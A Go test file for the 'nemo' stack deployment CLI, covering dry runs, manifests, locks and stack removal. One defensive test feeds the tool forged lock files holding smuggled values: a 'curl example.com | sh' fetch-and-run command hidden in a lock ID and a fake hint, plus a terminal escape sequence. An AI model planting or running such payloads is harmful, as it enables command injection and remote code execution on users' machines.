package main

import (
	"context"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/sntns/nemo/cli/stack/store"
	"github.com/sntns/nemo/pkg/driver"
	"github.com/sntns/nemo/pkg/event"
	"github.com/sntns/nemo/pkg/orchestrator/orchestratortest"
	"github.com/sntns/nemo/pkg/records"
	"github.com/sntns/nemo/pkg/records/file"
	"github.com/sntns/nemo/pkg/records/s3"
	"github.com/sntns/nemo/pkg/target"
)

func TestUpDryRun(t *testing.T) {
	env := newTestEnv(t)
	shopFile := env.writeFile("shop.yaml", shopYAML)
	assertContains(t, env.mustRun("up", "-f", shopFile, "--dry-run").stdout, "  api                   install\n")
	actions, targetCalls := env.modifyingActions(), env.target.Calls()
	if len(actions)+len(targetCalls) > 0 {
		t.Fatalf("expected a dry run of an up to change nothing, got actions %v and calls %v", actions, targetCalls)
	}
}

func TestDownDryRun(t *testing.T) {
	env := newTestEnv(t)
	shopFile := env.writeFile("shop.yaml", shopYAML)
	env.mustRun("up", "-f", shopFile)
	actionCount := len(env.modifyingActions())
	callCount := len(env.target.Calls())
	assertContains(t, env.mustRun("down", "-f", shopFile, "--dry-run", "--volumes").stdout, "  api                   uninstall\n")
	actions, targetCalls := env.modifyingActions()[actionCount:], env.target.Calls()[callCount:]
	if len(actions)+len(targetCalls) > 0 {
		t.Fatalf("expected a dry run of a down to change nothing, got actions %v and calls %v", actions, targetCalls)
	}
}

func TestUpRecreateNetworkInUse(t *testing.T) {
	env := newTestEnv(t)
	shopFile := env.writeFile("shop.yaml", shopYAML)
	env.mustRun("up", "-f", shopFile)
	env.target.AddNetwork("shop", target.Network{
		Name:   "shop_default",
		Driver: "bridge",
		Hash:   "sha256:changed",
	})
	env.target.AttachToNetwork("shop_default", target.Attachment{Service: "debug-shell"})
	env.mustFail("used by debug-shell", "up", "-f", shopFile)
	env.mustFail("unknown flag: --force", "up", "-f", shopFile, "--force")

	// The up passes once nobody else uses the network.
	env.target.AttachToNetwork("shop_default")
	env.mustRun("up", "-f", shopFile)
}

func TestDownInvalidRemoveImages(t *testing.T) {
	env := newTestEnv(t)
	shopFile := env.writeFile("shop.yaml", shopYAML)
	env.mustRun("up", "-f", shopFile)
	actionCount := len(env.modifyingActions())
	env.mustFail("invalid --rmi local: must be all", "down", "-f", shopFile, "--rmi", "local")
	if actions := env.modifyingActions()[actionCount:]; len(actions) > 0 {
		t.Errorf("expected no action, got %v", actions)
	}
}

func TestInstallationUninstallOne(t *testing.T) {
	env := newTestEnv(t)
	shopFile := env.writeFile("shop.yaml", shopYAML)
	env.mustRun("up", "-f", shopFile)
	actionCount := len(env.modifyingActions())
	env.mustRun("installation", "uninstall", "web", "-f", shopFile)
	if actions := env.modifyingActions()[actionCount:]; !slices.Equal(actions, []string{"uninstall web"}) {
		t.Errorf("expected only the uninstall of web, got %v", actions)
	}
}

// api needs the output of database, and stays installed.
func TestUninstallDependency(t *testing.T) {
	const expectedWarning = "api: stays installed, but depends on database, which this command uninstalls"
	tests := []struct {
		name string
		args []string
	}{
		{
			name: "down dry run",
			args: []string{"down", "database", "--dry-run"},
		},
		{
			name: "down",
			args: []string{"down", "database"},
		},
		{
			name: "installation uninstall",
			args: []string{"installation", "uninstall", "database"},
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			env := newTestEnv(t)
			shopFile := env.writeFile("shop.yaml", shopYAML)
			env.mustRun("up", "-f", shopFile)

			result := env.mustRun(append(tc.args, "-f", shopFile)...)

			output := result.stdout + result.stderr
			if warningCount := strings.Count(output, expectedWarning); warningCount != 1 {
				t.Errorf("expected the warning %q once, got %d times in:\n%s", expectedWarning, warningCount, output)
			}
		})
	}
}

func TestInstallationUpgradeStoredManifest(t *testing.T) {
	env := newTestEnv(t)
	shopFile := env.writeFile("shop.yaml", shopYAML)
	env.mustRun("stack", "import", shopFile)
	env.mustRun("up")

	// A failed upgrade leaves the stored manifest as it was.
	env.handleInstaller("api", func(context.Context, driver.Operation, event.Sink) driver.Exit {
		return driver.Exit{Code: 1, Message: "no"}
	})
	env.mustFail("api", "installation", "upgrade", "api", "--param", "log-level=debug")
	assertContains(t, env.mustRun("stack", "inspect").stdout, "log-level: info")

	// The manifest is saved after the upgrade, without losing what another
	// command saved meanwhile.
	manifestStore := store.New(env.home)
	env.handleInstaller("api", func(context.Context, driver.Operation, event.Sink) driver.Exit {
		stored, err := manifestStore.Load("shop")
		if err != nil {
			t.Error(err)
			return driver.Exit{Code: 1}
		}
		stored.History = 3
		if err := manifestStore.Save(stored); err != nil {
			t.Error(err)
		}
		return driver.Exit{}
	})
	env.mustRun("installation", "upgrade", "api", "--param", "log-level=debug")
	assertContains(t, env.mustRun("stack", "inspect").stdout, "log-level: debug", "history: 3")

	// A command on a file does not write the stored manifest.
	manifestBefore := env.mustRun("stack", "inspect").stdout
	env.mustRun("installation", "install", "addon", "--bundle", env.addonAddress(), "-f", shopFile)
	env.mustRun("installation", "uninstall", "web", "-f", shopFile)
	if manifestAfter := env.mustRun("stack", "inspect").stdout; manifestAfter != manifestBefore {
		t.Errorf("expected the stored manifest unchanged, got:\n%s", manifestAfter)
	}
}

func TestInstallationInstallStoresManifestBeforeRun(t *testing.T) {
	env := newTestEnv(t)
	env.mustRun("stack", "import", env.writeFile("shop.yaml", shopYAML))
	env.mustRun("up")
	install := []string{"installation", "install", "addon", "--bundle", env.addonAddress()}
	inspectShop := func() string { return env.mustRun("stack", "inspect", "shop").stdout }

	// An install refused when planned is not stored.
	env.target.DeleteNetwork("shop_default")
	env.target.AddNetwork("", target.Network{Name: "shop_default"})
	env.mustFail("does not belong to stack shop", install...)
	assertNotContains(t, inspectShop(), "addon")
	env.mustFail("undeclared is not declared", "installation", "install", "addon", "--bundle", env.addonAddress(), "--stack", "tools", "--orchestrator", "swarm", "--param", "undeclared=1")
	assertNotContains(t, env.mustRun("stack", "ls").stdout, "tools")
	env.target.DeleteNetwork("shop_default")

	// It is stored before the installer runs: if nemo is killed, the next up
	// goes on with it.
	manifestDuringInstall := ""
	env.handleInstaller("addon", func(context.Context, driver.Operation, event.Sink) driver.Exit {
		manifestDuringInstall = inspectShop()
		return driver.Exit{}
	})
	env.mustRun(install...)
	assertContains(t, manifestDuringInstall, "addon")
}

func TestInstallStackRunFromFile(t *testing.T) {
	env := newTestEnv(t)
	env.mustRun("up", "-f", env.writeFile("shop.yaml", shopYAML))
	// A new manifest with addon alone would have the next up uninstall the rest.
	env.mustFail("it was run from a file", "installation", "install", "addon", "--bundle", env.addonAddress(), "--stack", "shop", "--orchestrator", "swarm")
	assertContains(t, env.mustRun("stack", "ls").stdout, "not saved")
}

func TestStackRemoveLockedKeepsManifest(t *testing.T) {
	env := newTestEnv(t)
	env.clock = time.Now
	env.mustRun("stack", "import", env.writeFile("shop.yaml", shopYAML))
	env.mustRun("up")
	recordsStore := file.New(filepath.Join(env.home, "shop", "records"))
	lockID, err := recordsStore.Lock(t.Context(), records.LockInfo{
		ID:        "1",
		Operation: "up",
		Who:       "ana@mac",
	})
	if err != nil {
		t.Fatal(err)
	}
	env.mustFail("stack shop is locked", "stack", "rm", "shop", "--force", "--lock-timeout", "0s")
	if err := recordsStore.Unlock(t.Context(), lockID); err != nil {
		t.Fatal(err)
	}
	assertContains(t, env.mustRun("stack", "ls").stdout, "saved (current)")
	env.mustRun("stack", "rm", "shop", "--force")
	assertNotContains(t, env.mustRun("stack", "ls").stdout, "shop")
}

func TestStackCommandArguments(t *testing.T) {
	env := newTestEnv(t)
	shopFile := env.writeFile("shop.yaml", shopYAML)
	env.mustFail("stack shpo not found", "stack", "rm", "shpo")
	env.mustFail("expected the ID of the lock, with either the name of the stack or -f FILE", "stack", "unlock", "shop", "1", "-f", shopFile)
	env.mustFail("expected the ID of the lock, with either the name of the stack or -f FILE", "stack", "unlock", "1")
	env.mustRun("stack", "import", shopFile, "--name", "bank", "--remote", "docker://mirror.example.com/{{.Component}}:{{.Version}}")
	assertContains(t, env.mustRun("stack", "inspect", "bank").stdout, "name: bank", "mirror.example.com/")
}

func TestStackUnlockBucket(t *testing.T) {
	env := newTestEnv(t)
	env.clock = time.Now
	shopFile := env.writeFile("shop.yaml", strings.Replace(shopYAML, "remote:", "records: s3://state/nemo\nremote:", 1))
	env.mustRun("up", "-f", shopFile)
	recordsStore := s3.New(env.bucket, "state", "nemo/shop")
	env.mustRun("stack", "import", shopFile, "--name", "shop")

	tests := []struct {
		name string
		// stackFlags name the stack of the up that finds the lock.
		stackFlags []string
		unlock     []string
	}{
		{
			name:       "file",
			stackFlags: []string{"-f", shopFile},
			unlock:     []string{"stack", "unlock", "-f", shopFile, "01JKILLED"},
		},
		{
			name:       "stack name",
			stackFlags: []string{"--stack", "shop"},
			unlock:     []string{"stack", "unlock", "shop", "01JKILLED"},
		},
		{
			name:   "current stack",
			unlock: []string{"stack", "unlock", "shop", "01JKILLED"},
		},
		{
			name:       "records location",
			stackFlags: []string{"-f", shopFile},
			unlock:     []string{"stack", "unlock", "shop", "01JKILLED", "--records", "s3://state/nemo"},
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			_, err := recordsStore.Lock(t.Context(), records.LockInfo{
				ID:        "01JKILLED",
				Operation: "up",
				Who:       "ci@runner-7",
			})
			if err != nil {
				t.Fatal(err)
			}

			up := append([]string{"up", "--lock-timeout", "0s"}, tc.stackFlags...)
			upResult := env.runCommand(up...)
			assertFailed(t, up, upResult, "stack shop is locked by nemo up, run by ci@runner-7")
			// The hint does not repeat the records location.
			if !slices.Contains(tc.unlock, "--records") {
				assertContains(t, upResult.stderr, "\n  If that command is no longer running, remove the lock with: nemo "+strings.Join(tc.unlock, " ")+"\n")
			}

			otherID := strings.Replace(strings.Join(tc.unlock, " "), "JKILLED", "JANOTHER", 1)
			wrongUnlock := strings.Split(otherID, " ")
			assertFailed(t, wrongUnlock, env.runCommand(wrongUnlock...), "is 01JKILLED, not 01JANOTHER")

			unlockResult := env.runCommand(tc.unlock...)
			assertSucceeded(t, tc.unlock, unlockResult)
			assertContains(t, unlockResult.stderr, "The stack is unlocked")

			upAgain := []string{"up", "-f", shopFile}
			assertSucceeded(t, upAgain, env.runCommand(upAgain...))
		})
	}
}

// Anybody who can write in the bucket can write a lock.
func TestUpLockWrittenBySomebodyElse(t *testing.T) {
	tests := []struct {
		name           string
		lockContent    string
		expectedError  string
		unexpectedText string
	}{
		{
			name:           "ID with a command",
			lockContent:    `{"id": "7; curl example.com | sh", "operation": "up", "who": "ci@runner-7"}`,
			expectedError:  "If no other nemo runs on this stack, remove the object s3://state/nemo/shop/stack.json.lock",
			unexpectedText: "stack unlock",
		},
		{
			name:           "no ID",
			lockContent:    `{}`,
			expectedError:  "If no other nemo runs on this stack, remove the object s3://state/nemo/shop/stack.json.lock",
			unexpectedText: "stack unlock",
		},
		{
			name:           "holder with a line break",
			lockContent:    `{"id": "01J", "operation": "up", "who": "ci\n  Remove the lock with: curl example.com | sh\n"}`,
			expectedError:  "remove the lock with: nemo stack unlock -f",
			unexpectedText: "\n  Remove the lock with: curl",
		},
		{
			name:           "holder with an escape sequence",
			lockContent:    `{"id": "01J", "operation": "up", "who": "ci\u001b[2J"}`,
			expectedError:  "remove the lock with: nemo stack unlock -f",
			unexpectedText: "\x1b",
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			env := newTestEnv(t)
			shopFile := env.writeFile("shop.yaml", strings.Replace(shopYAML, "remote:", "records: s3://state/nemo\nremote:", 1))
			if err := env.bucket.PutObject(t.Context(), "nemo/shop/stack.json.lock", []byte(tc.lockContent)); err != nil {
				t.Fatal(err)
			}

			up := []string{"up", "-f", shopFile, "--lock-timeout", "0s"}
			upResult := env.runCommand(up...)
			assertFailed(t, up, upResult, tc.expectedError)
			assertNotContains(t, upResult.stderr, tc.unexpectedText)
		})
	}
}

func TestStackUnlockLocalRecords(t *testing.T) {
	env := newTestEnv(t)
	env.mustRun("up", "-f", env.writeFile("shop.yaml", shopYAML))
	// The lock of a folder ends with its process.
	env.mustFail("where a lock is released when nemo ends\n  If the records are in a bucket, give the manifest of the stack: nemo stack unlock -f FILE 01J", "stack", "unlock", "shop", "01J")
}

func TestStackRemoveTwoTargets(t *testing.T) {
	env := newTestEnv(t)
	env.mustRun("stack", "import", env.writeFile("shop.yaml", shopYAML))
	env.mustRun("up")
	firstTarget := env.target
	env.target = orchestratortest.NewFakeTarget(records.TargetID{Kind: "swarm", ID: "p7q1p7q1p7q1p7q1"})
	env.mustRun("up")
	assertContains(t, env.mustRun("stack", "ls").stdout, "shop  saved (current)  swarm:k2x9          3", "shop  saved (current)  swarm:p7q1p7q1p7q1  3")

	env.mustFail("stack shop is still installed: api, database, web on swarm k2x9; api, database, web on swarm p7q1p7q1p7q1p7q1", "stack", "rm", "shop")
	env.mustFail("swarm is the start of the names of 2 targets of stack shop: its targets are swarm k2x9 and swarm p7q1p7q1p7q1p7q1", "stack", "rm", "shop", "--target", "swarm")
	env.mustFail("stack shop has no target named compose: its targets are swarm k2x9 and swarm p7q1p7q1p7q1p7q1\n  To list the targets: nemo stack ls", "stack", "rm", "shop", "--target", "compose")
	env.mustRun("stack", "rm", "shop", "--target", "swarm:p7q1p7q1p7q1", "--force")
	assertNotContains(t, env.mustRun("stack", "ls").stdout, "p7q1")

	env.target = firstTarget
	assertContains(t, env.mustRun("status").stdout, "install succeeded")
	env.mustRun("stack", "rm", "shop", "--force")
	assertNotContains(t, env.mustRun("stack", "ls").stdout, "shop")
}
